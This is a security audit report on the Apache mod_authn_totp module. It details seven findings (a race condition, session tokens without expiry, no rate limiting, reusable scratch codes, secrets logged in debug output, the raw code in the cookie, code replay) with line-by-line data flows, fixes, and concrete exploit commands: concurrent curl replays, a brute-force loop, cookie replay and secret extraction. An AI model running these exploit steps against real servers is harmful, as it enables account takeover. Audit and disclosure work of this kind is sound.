# Findings Detail — mod_authn_totp

Complete data flows and exact exploit payloads for HIGH and MEDIUM findings. All line numbers reference `mod_authn_totp.c` unless stated.

## Finding 1 — HIGH: Lost-update race defeats `disallow_reuse` and rate limiting

### Data flow

**Entry:** `authn_totp_check_password` (line 1062) — Apache passes attacker's `user` and `password` from decoded `Authorization: Basic ...` header.

1. Line 1068: `apr_time_t timestamp = apr_time_now();` — request-local T1 for Child1, T2 for Child2 (T2 > T1).
2. Line 1079: `is_alnum_str(user)` — passes (U is alnum).
3. Line 1098: `get_user_config(r, user)` → reads `<tokenDir>/U` config (secret, `disallow_reuse=true`).
4. Line 1115: `check_rate_limit(r, timestamp, user, totp_config)` — if rate limiting configured, runs the same raced update on `U.logins` (see below). Default (unconfigured) returns true immediately (line 1030).
5. Line 1133: `if (totp_code == user_code)` — match (captured code reused within its 30s step).
6. Line 1134: `mark_code_invalid(r, timestamp, user, totp_config, user_code)` (line 868) → line 886 `code_filepath = apr_psprintf(r->pool, "%s/%s.codes", conf->stateDir, user)` → line 897 `check_n_update_file_helper(r, code_filepath, &login_data{timestamp=T, totp_code=code}, sizeof(totp_login_rec), cb_check_code, &cb_data)`.
7. `check_n_update_file_helper` (line 451):
   - Line 468: `tmp_filepath = apr_psprintf(r->pool, "%s.%" APR_TIME_T_FMT, filepath, timestamp)` → tmp1 for Child1, tmp2 for Child2 (different T → different name).
   - Line 470-482: open tmp with `APR_FOPEN_EXCL | APR_FOPEN_CREATE | APR_FOPEN_WRITE | APR_FOPEN_TRUNCATE`, perms `APR_UREAD|APR_UWRITE`.
   - Line 490: open target `<stateDir>/U.codes` READ-only. (No lock.)
   - Line 516: `apr_mmap_create(&target_mmap, target_file, 0, target_finfo.size, APR_MMAP_READ, r->pool)`.
   - Line 526: `apr_file_close(target_file)` — no lock was ever taken.
   - Line 530-564: iterate entries, call `cb_check_code(entry, file_data, cb_data)`. Both children read the SAME pre-write state.
   - `cb_check_code` (line 836): `old` is each existing entry. Line 845: `(pNew->timestamp - pOld->timestamp) <= timedelta` — tolerance check for retention. Line 847: match on `totp_code == pOld->totp_code && data->conf->disallow_reuse` → with disallow_reuse on, would increment `res`; but neither child sees the other's `(T,C)` entry in its read, so `res` stays 0 for both.
   - Line 571: `cb_check_code(entry, NULL, cb_data)` (new entry) → line 854 returns true → entry appended.
   - Line 591: close tmp.
   - Line 593: `apr_file_rename(tmp_filepath, filepath, r->pool)` — atomic rename. Child1's tmp1 renames first (target = `[old + (T1,C)]`), then Child2's tmp2 renames (target = `[old + (T2,C)]`) — **Child1's `(T1,C)` is lost, overwritten by Child2's rename.**
8. Line 907: `return (cb_data.res == 0)` — both children have `res=0` → both return true.
9. Lines 1135-1147: both children: `is_session_cookie_available()` → generate token → `set_session_auth` → `return AUTH_GRANTED`.

### Exact exploit

```
# Victim has valid TOTP code C at time T (within 30s step, or (2*window+1)*30s window).
# Capture C via shoulder-surf / MITM / log / phishing.

# Attacker sends N concurrent requests in parallel:
for i in $(seq 1 N); do
  curl -k -u "victim:$C" https://target.example.com/protected/ &
done
wait

# All N receive HTTP 200 (AUTH_GRANTED). disallow_reuse defeated.
# File-based consequence: U.codes ends up with [(T2,C)] (only last writer wins);
# subsequent sequential replay of C is correctly denied (cb finds (T2,C) → res=1).
# But the N concurrent grants already happened.
```

The race window is between line 516 (mmap read) and line 593 (rename). For a small state file this is single-digit milliseconds — trivially hit with concurrent HTTP requests under Apache prefork or event MPM.

### Rate-limit bypass

Same race on `U.logins` via `check_rate_limit` (line 1019) → `check_n_update_file_helper` (line 1046), called at line 1115 *before* password validation. `cb_rate_limit` (line 991) counts in-window entries; the check at line 1056 is `res <= rate_limit_count`. N concurrent attempts (any password) all read the stale `U.logins`, all pass, all write, last-writer-wins undercounts. Rate limiting fully bypassable by concurrency.

### What the baseline comparable does

`libpam-google-authenticator` added file locking (advisory `flock` on a per-user lock file or the state file) specifically to close this class — the locking was added after reports of code-reuse races. This module has zero locking primitives (confirmed by grep). Same class, unpatched.

### Remediation

Take an advisory exclusive lock on a per-user lock file (e.g., `<stateDir>/<user>.lock`) with `apr_file_lock(fd, APR_FLOCK_EXCLUSIVE)` before the read at line 490, hold across the read-write-rename, release after `apr_file_rename` at line 593. The lock fd must be a dedicated handle (not the mmap-closed target fd at line 526). Alternative: `OFD locks` (Linux 3.15+) via `fcntl(F_OFD_SETLK, F_WRLCK)` for process-safe exclusive access under multi-threaded MPMs.

```c
// In check_n_update_file_helper, after computing tmp_filepath (line 468):
const char *lock_filepath = apr_pstrcat(r->pool, filepath, ".lock", NULL);
apr_file_t *lock_file;
apr_status_t lock_status = apr_file_open(&lock_file, lock_filepath,
    APR_FOPEN_CREATE | APR_FOPEN_READ | APR_FOPEN_WRITE,
    APR_UREAD | APR_UWRITE, r->pool);
if (lock_status != APR_SUCCESS) return lock_status;
if ((lock_status = apr_file_lock(lock_file, APR_FLOCK_EXCLUSIVE)) != APR_SUCCESS) {
    apr_file_close(lock_file);
    return lock_status;
}
// ... existing read-modify-rename ...
// before final return, at every exit path:
apr_file_unlock(lock_file);
apr_file_close(lock_file);
```

## Finding 2 — HIGH: Session token has no enforceable expiry; stolen cookie replayable indefinitely

### Data flow

**Entry:** `authn_totp_check_authn` (line 1196) —Apache calls the `check_authn` hook with the request.

1. Line 1210: `is_session_cookie_available()` — mod_session loaded. Returns true (else DECLINED).
2. Line 1221: `get_session_auth(r, &sent_user, &sent_password, &sent_token)` — reads three values from the session cookie (attacker-replayed). `sent_user=U`, `sent_password=C`, `sent_token=base64(T).base64(HMAC)`.
3. Line 1223: all three non-NULL.
4. Line 1225: `sent_hash = apr_palloc(r->pool, APR_SHA1_DIGESTSIZE);` 
5. Line 1225: `parse_authn_token(r, sent_token, &sent_timestamp, &sent_hash)` — parses `sent_timestamp = T` (the original login time, attacker-supplied from the stolen cookie), `sent_hash = HMAC-SHA1(secret, C||T)`.
6. Line 1228: `is_alnum_str(sent_user)` — passes.
7. Line 1249: `totp_config = get_user_config(r, sent_user)` — loads the real secret for U.
8. Line 1267: `sent_totp_code = (unsigned int) apr_atoi64(sent_password);` — = C.
9. Lines 1270-1272: `hash = generate_token_hash(r->pool, sent_timestamp, sent_totp_code, totp_config)` — recomputes HMAC-SHA1(secret_U, C||T).
10. Line 1274: `memcmp(hash, sent_hash, APR_SHA1_DIGESTSIZE)` — **matches** (the cookie is intact; HMAC is a pure function of secret+code+timestamp, all from the cookie).
11. **Critical gap: no `apr_time_now()` call anywhere in `authn_totp_check_authn` (lines 1196-1294). No comparison of `sent_timestamp` against current time or `conf->expires`.**
12. Line 1275: `verify_totp_code(r, sent_timestamp, sent_user, totp_config, sent_totp_code)` (line 946) — called with `sent_timestamp = T` (from cookie), NOT current time.
13. Line 964: `code_filepath = apr_psprintf(r->pool, "%s/%s.codes", conf->stateDir, user)`.
14. Line 972-973: `login_data.timestamp = timestamp;` where `timestamp` = `sent_timestamp` = T (passed-in).
15. Line 975-977: `check_n_update_file_helper(r, code_filepath, &login_data, sizeof(totp_login_rec), cb_verify_code, &cb_data)`.
16. `check_n_update_file_helper` line 463: `timestamp = *((apr_time_t *) entry) = T`. Line 534: `if (timestamp >= entry_time)` — for the original entry `(T, C)` (created at the original legitimate login): `T >= T` → true.
17. `cb_verify_code` (line 913) with `old = &original_entry`:
    - Line 922: `(pNew->timestamp - pOld->timestamp) <= apr_time_from_sec(data->exp)` → `T - T = 0 <= 3600s` → true.
    - Line 924-926: `if (pOld->timestamp == pNew->timestamp && pOld->totp_code == pNew->totp_code) data->res++` → match → `res=1`.
    - Line 927: `return true` (keep the entry).
18. Line 932: `cb_verify_code` for `old == NULL` (new entry) returns `false` — no new entry appended.
19. Lines 536-553: the kept original entry is rewritten to the tmp file. Line 593: `apr_file_rename(tmp → code_filepath)` — the original `(T, code)` entry is preserved in `U.codes`.
20. Line 985: `return (cb_data.res == 1)` — **returns true**.
21. Line 1275: `verify_totp_code` returns true → lines 1276-1279: log + `return OK`. **Access granted at any time R with the stolen time-T cookie.**

### Exact exploit

```
# 1. Legitimate user logs in via Basic auth at time T. Inspect their session cookie
#    (via XSS, shared computer, MITM-no-TLS, proxy log, backup). The cookie contains:
#    realm-<AuthName>-user=victim
#    realm-<AuthName>-pw=<6-digit-code-at-time-T>
#    realm-<AuthName>-totp-token=base64(T).base64(hmac(secret, code||T))

# 2. Any time later (days/weeks/months), attacker sends requests with the cookie
#    intact (mod_session_cookie must accept it; if SessionMaxAge is set client-side
#    expiry may bite — but an attacker stealing the raw cookie value can replay it
#    from any client):

curl -b "session=<stolen-session-cookie-value>" https://target.example.com/protected/

# Server recomputes HMAC with secret+code+T, matches sent_hash, finds (T, code)
# still in U.codes, returns 200. Indefinitely, until/unless the legitimate user
# does a fresh Path A login (which evicts (T, code) via cb_check_code with newer timestamp).
```

### What the baseline comparable does

Most session/JWT libraries include an explicit `exp` claim check against current time. `mod_session` itself provides `SessionMaxAge` (default 0 = unlimited) for client-side cookie lifetime, but the module's *token itself* has no server-side expiry validation. The combination of `verify_totp_code` using the cookie-supplied timestamp as the eviction reference (not `apr_time_now()`) defeats the intended `TOTPAuthExpires` enforcement.

### Remediation

In `authn_totp_check_authn`, before `verify_totp_code` (line 1275), add an explicit freshness check against current time:

```c
apr_time_t now = apr_time_now();
if ((now - sent_timestamp) > apr_time_from_sec(conf->expires)) {
    ap_log_rerror(APLOG_MARK, APLOG_DEBUG, 0, r,
                  "authn_totp_check_authn: token expired (now=%" APR_TIME_T_FMT
                  ", sent=%" APR_TIME_T_FMT ", max=%ld)",
                  now, sent_timestamp, conf->expires);
    return DECLINED;
}
```

Additionally, change `verify_totp_code` to accept `current_timestamp` as separate parameter and pass `apr_time_now()` from the caller; use `current_timestamp` (not `sent_timestamp`) as the eviction reference inside `cb_verify_code` and `check_n_update_file_helper` retention logic.

## Finding 3 — HIGH: No default rate limiting — 6-digit code brute-forceable

### Data flow

**Entry:** `authn_totp_check_password` (line 1062).

1. Line 1098: `totp_config = get_user_config(r, user)` — reads user file. If no `RATE_LIMIT` line (default), `rate_limit_count = 0`, `rate_limit_seconds = 0` (memset at line 280).
2. Line 1115: `check_rate_limit(r, timestamp, user, totp_config)` (line 1019).
3. Line 1030: `if (totp_config->rate_limit_count == 0) return true;` — **no-op, returns true.**
4. Authentication proceeds to password validation (lines 1124-1183) with no throttle. Each failed attempt is cheap (one file read + one HMAC + compare = `AUTH_DENIED`).

The 6-digit code space is 1,000,000 values (line 434: `totp_code %= 1000000`). With default `window_size = 0` (memset at line 280; only set per-user-file via `WINDOW_SIZE` directive at lines 294-305), exactly 1 valid code per 30-second step. No application-layer throttle.

### Exact exploit

```bash
# Unauthenticated. Knows username "victim" (discovered via email format, LDAP, etc.).
# Default config (RATE_LIMIT not set). No mod_evasive, no fail2ban.

# Parallel brute force, ~1000 req/s achievable across distributed clients:
while true; do
  for guess in $(shuf -i 0-999999 | head -1000); do
    code=$(printf "%06d" $guess)
    curl -s -o /dev/null -w "%{http_code}\n" -u "victim:$code" \
         https://target.example.com/protected/ &
  done
  wait
  # 30s window = ~1000 guesses; rotate as the TOTP step changes
done

# Expected time: ~1 hour for 97% success at 1000 guesses/s across 120 windows.
# Each request: one file read + HMAC + compare = ~ms. Server-side CPU bound
# only if no network limit. No lockout, no throttle, no account freeze.
```

### What the baseline comparable does

`libpam-google-authenticator` has the same opt-in `RATE_LIMIT` from the user file. The difference: PAM is typically the *second* factor alongside a password (large search space). In TOTP-only Apache mode (this audit's scope), the 6-digit code IS the whole authentication — the 2FA assumption that made opt-in rate limiting acceptable no longer holds. The module inherits a safe-for-2FA default that is unsafe-for-TOTP-only.

### Remediation

Enforce a server-wide default rate limit (new Apache directive, e.g., `TOTPAuthRateLimitDefault 5 300`) applied when the per-user config has no `RATE_LIMIT`. Or refuse to authenticate (fail-closed) if no rate limit is configured when the module is the sole auth provider. At minimum, document prominently in the README that TOTP-only deployments MUST set `RATE_LIMIT` in every user's config file (and layer `mod_evasive` or equivalent). Recommend a global default in the module itself.

## Finding 4 — HIGH: Scratch codes never permanently consumed

### Data flow

**Entry:** `authn_totp_check_password` (line 1062), 8-digit scratch-code path (lines 1156-1183).

1. Lines 1156-1183: loop `for (i = 0; i < totp_config->scratch_codes_count; ++i)` — compares `totp_config->scratch_codes[i] == user_code` (line 1163). `scratch_codes[]` was populated in `read_user_config` lines 360-376 (read-only from the user file).
2. On match, line 1164: `mark_code_invalid(r, timestamp, user, totp_config, user_code)` — writes `(apr_time_now(), scratch_code)` to `U.codes` and returns `cb_data.res == 0` (line 907).
3. `mark_code_invalid` does NOT modify `scratch_codes[]` and does NOT rewrite the user config file. The scratch code remains in `scratch_codes[]` for the process lifetime and in the on-disk config file permanently.
4. **`disallow_reuse` off (default):** `cb_check_code` (line 847) — `if (... && data->conf->disallow_reuse) data->res++` — with disallow_reuse false, `res` never increments → `mark_code_invalid` always returns true → scratch code accepted every request.
5. **`disallow_reuse` on:** scratch code blocked only while `(T, scratch_code)` remains in `U.codes`. The entry is evicted by the next `mark_code_invalid` call whose `timestamp > T + TOTPAuthExpires` (line 845: `(pNew->timestamp - pOld->timestamp) > timedelta` → line 851 return false → entry not kept). After eviction, scratch code works again.

### Exact exploits

**With `disallow_reuse` off (default):**
```bash
# Attacker captures a scratch code (leaked config, shoulder-surf, log).
# Reuse indefinitely — every request is granted:
for i in $(seq 1 1000); do
  curl -u "victim:12345678" https://target.example.com/protected/
done
# All 1000 succeed.
```

**With `disallow_reuse` on:**
```bash
# Victim legitimately uses scratch code at time T. (T, code) written to U.codes.
# Attacker waits TOTPAuthExpires + 1 second (default 3601s ≈ 1 hour + 1s).
sleep 3601
# Eviction: next call to mark_code_invalid (any login, even denied) with
# timestamp > T+3600 drops (T, code) from U.codes.
# Attacker sends the same scratch code:
curl -u "victim:12345678" https://target.example.com/protected/
# mark_code_invalid sees no matching (T, code) → res=0 → returns true → AUTH_GRANTED.
# Repeat: scratch code is never permanently consumed.
```

### What the baseline comparable does

`libpam-google-authenticator` rewrites `~/.google_authenticator` to remove used scratch codes from the file (the `used_scratch_codes` or equivalent list). They are permanently consumed. This module has no write-back path to the config file at all — `read_user_config` only reads.

### Remediation

On successful scratch code use (line 1164), rewrite the user config file to remove the matched code (preserving the secret and other codes). Alternatively, maintain a separate permanent `consumed-scratch` state file (never evicted, checked in `authn_totp_check_password` alongside `.codes`). The second approach is simpler and avoids rewriting the secret file:

```c
// In authn_totp_check_password, scratch-code path (line 1163), on match:
if (is_scratch_consumed(r, user, user_code)) {
    ap_log_rerror(..., "scratch code already consumed"); return AUTH_DENIED;
}
if (mark_code_invalid(...)) {
    mark_scratch_consumed(r, user, user_code);  // append to <stateDir>/U.scratch (permanent)
    ...
}
```

## Finding 5 — MEDIUM: TOTP shared secrets leaked to error logs

### Data flow

**Entry:** `authn_totp_check_password` (line 1062) and `authn_totp_check_authn` (line 1196).

1. Line 55: `#define DEBUG_TOTP_AUTH` — unconditional compile-time define, no build flag, no `#ifdef` guard at the define site.
2. `authn_totp_check_password` line 1098: `totp_config = get_user_config(r, user)`.
3. Lines 1104-1112:
   ```c
   #ifdef DEBUG_TOTP_AUTH
       tmp = apr_pencode_base16_binary(r->pool, totp_config->shared_key,
                                       totp_config->shared_key_len,
                                       APR_ENCODE_COLON, NULL);
       ap_log_rerror(APLOG_MARK, APLOG_DEBUG, 0, r,
                     "secret key is \"%s\", secret length: %ld",
                     tmp, totp_config->shared_key_len);
   #endif
   ```
   Logs the permanent TOTP shared secret as colon-separated hex at `APLOG_DEBUG`.
4. Identical block at lines 1256-1264 in `authn_totp_check_authn`.
5. `Makefile` line 6: `$(APXS) -I./include -c $^` — no `-DDEBUG_TOTP_AUTH` flag (because the source already defines it). Every build has the define.
6. `README` line 80: `"To get verbose logs comile with DEBUG_TOTP_AUTH add this to your site configuration: LogLevel authn_totp_module:debug"` — actively encourages operators to set `LogLevel authn_totp_module:debug`. Since the define is already on, the only step needed is the `LogLevel` directive, and the README instructs it. Misleading: implies the define is opt-in when it isn't.

Additional non-gated credential leaks at `APLOG_DEBUG` (always compiled in, regardless of `DEBUG_TOTP_AUTH`):
- Lines 657-660: token + TOTP code
- Lines 822-825: session user, password (raw code), token
- Lines 1128-1131: expected + input TOTP codes
- Lines 1159-1161: expected + input scratch codes
- Lines 1185-1187: denied password (raw code)

### Exact exploit

```apache
# Operator troubleshooting auth issue, follows README:

<VirtualHost *:443>
  ...
  LogLevel authn_totp_module:debug
  ...
</VirtualHost>

# Every auth request now logs user shared secrets to /var/log/apache2/error.log:
# [debug] ... secret key is "AA:BB:CC:DD:...", secret length: 20
```

```bash
# Attacker reads the error log (operator with debug logging, adm group member,
# log aggregator like Fluentd/Filebeat piping to central logging, SIEM ingestion,
# container stdout/stderr in containerized Apache, backup, monitoring alert).

# From the log line, extract the colon-hex secret:
secret_hex="AA:BB:CC:..."
secret_bytes=$(echo "$secret_hex" | tr -d ':')
# Import into any TOTP app (Google Authenticator: enter as base32;
# oathtool: oathtool --totp -b $(base32-encode $secret_bytes))
# Generate valid 6-digit codes forever — the secret does not rotate.
oathtool --totp -d 6 -b "$(echo $secret_bytes | xxd -r -p | base32)"
```

### What the baseline comparable does

`libpam-google-authenticator` also logs secrets at debug historically, but PAM logs (`/var/log/auth.log`) are typically mode 640 root:adm — narrower access. Apache error logs are frequently broader (`/var/log/apache2/error.log` often adm group readable, plus log-aggregation pipelines, plus container stdout). The threat model is wider here.

### Remediation

- Remove `#define DEBUG_TOTP_AUTH` from line 55.
- Delete the secret-logging blocks (lines 1104-1112, 1256-1264). Never log the raw shared key at any level.
- Remove/redact all credential values (codes, tokens, passwords) from the non-gated debug log lines (657-660, 822-825, 1128-1131, 1159-1161, 1185-1187). Log only outcomes and non-sensitive context.
- If secret logging is genuinely needed for debugging, gate behind a separate runtime directive (e.g., `TOTPDebugSecret on`, default off, with a startup warning when enabled).
- Update README: remove the instruction to enable debug-level logging, or add a prominent warning about secret exposure.

## Finding 6 — MEDIUM: Raw TOTP code stored in session cookie; encryption undocumented

### Data flow

**Entry:** Path A success → `set_session_auth` (line 769).

1. Line 1137-1139 (`authn_totp_check_password`, TOTP path): `token = generate_authn_token(...); tmp = apr_psprintf(r->pool, "%6.6u", user_code);` then line 1140: `set_session_auth(r, user, tmp, token)`. `tmp` is the raw 6-digit TOTP code as a string.
2. `set_session_auth` (line 769):
   - Line 776-778: `ap_session_set_fn(r, z, "<authname>-user", user)`.
   - Line 779-781: `ap_session_set_fn(r, z, "<authname>-pw", password)` — where `password` = `tmp` = raw 6-digit code.
   - Line 782-783: `ap_session_set_fn(r, z, "<authname>-totp-token", token)`.
3. Scratch-code path: line 1169-1171 same pattern with `tmp = apr_psprintf("%8.8u", user_code)`.
4. `ap_session_set_fn` writes into `mod_session`'s session record. With `mod_session_cookie` (README line 10) as the backend and no `SessionCryptoKey`, the session cookie (after `mod_session` encodes it) contains all three values in plaintext/base64.
5. Path B `authn_totp_check_authn` line 1267: `sent_totp_code = apr_atoi64(sent_password)` — reads `sent_password` back from the session, parses to integer, uses as the code input to `generate_token_hash` (line 1270). The raw code is necessary to recompute the HMAC, so storing it is intrinsic to the current client-side-state design.

### Exact exploit

```
# Victim logs in. Their browser has a session cookie:
# session=<base64-of-user|pw|token>
# pw is the raw 6-digit TOTP code.

# Attacker steals the cookie (XSS, malicious browser extension, shared computer,
# MITM without TLS, proxy that logs cookies, backup, container log scrape).

# From the stolen cookie value:
echo "<stolen-session-cookie>" | base64 -d
# → "...|user=victim|pw=123456|token=...". Extract pw.

# Now attacker has two attack paths:
# (a) Use the full session cookie → Path B replay (see Finding 2 — indefinite).
# (b) Use just the raw code via Path A directly:
curl -u "victim:123456" https://target.example.com/protected/
# Within the TOTP code's 30s validity window (or until disallow_reuse blocks it,
# if configured) → AUTH_GRANTED. No cookie forgery needed.
```

### What the baseline comparable does

Standard session-cookie theft already grants session access. The module's contribution: (a) stores a secondary credential (the raw code) in the cookie enabling a *distinct* Path A replay path, and (b) provides no documentation or default enforcing that `mod_session_crypto` + `SessionCryptoKey` is required. The README deployment config (lines 39-57) shows the TOTP-only setup with no `SessionCryptoKey`.

### Remediation

- Document that `mod_session_crypto` with `SessionCryptoKey` is mandatory for TOTP-only deployments.
- Better: redesign to store only an opaque server-side session ID. The server keeps a record of `(session_id, user, issued_token, expiry)`. The cookie holds only `session_id`. Path B looks up the server-side record and validates against the stored issued token, never exposing the raw code client-side.

## Finding 7 — MEDIUM: TOTP code replay within validity window when `DISALLOW_REUSE` off (default)

### Data flow

**Entry:** `authn_totp_check_password` (line 1062).

1. Line 1098: `totp_config = get_user_config(r, user)` — `disallow_reuse` defaults false (memset line 280; only true if user file has `"DISALLOW_REUSE"`).
2. Lines 1124-1153: `for (i = -(totp_config->window_size); i <= totp_config->window_size; ++i)` — with default `window_size = 0`, only the current 30-second step's code is checked.
3. Line 1126: `totp_code = generate_totp_code(totp_timestamp + i, totp_config)`.
4. Line 1133: `if (totp_code == user_code)` — attack code matches.
5. Line 1134: `mark_code_invalid(r, timestamp, user, totp_config, user_code)`.
6. `mark_code_invalid` → `cb_check_code` line 847: `if ((pNew->totp_code == pOld->totp_code) && data->conf->disallow_reuse) data->res++` — with disallow_reuse false, `res` never increments → `mark_code_invalid` returns `res==0` → true → AUTH_GRANTED.

### Exact exploit

```
# Attacker observes victim type TOTP code "123456" on screen (shoulder-surf),
# or intercepts it (network/log). Within the current 30-second validity window
# (default window_size=0), attacker sends:

curl -u "victim:123456" https://target.example.com/protected/

# mark_code_invalid returns true → AUTH_GRANTED. No second factor to defeat.
```

### What the baseline comparable does

`libpam-google-authenticator` has the same opt-in `DISALLOW_REUSE`. In 2FA the password compensates. In TOTP-only mode the small 30s replay window is enough for an automated attacker who has observed the code.

### Remediation

Default `disallow_reuse` to true, or enforce it when no password factor is configured. Document that `DISALLOW_REUSE` is required for safe TOTP-only operation.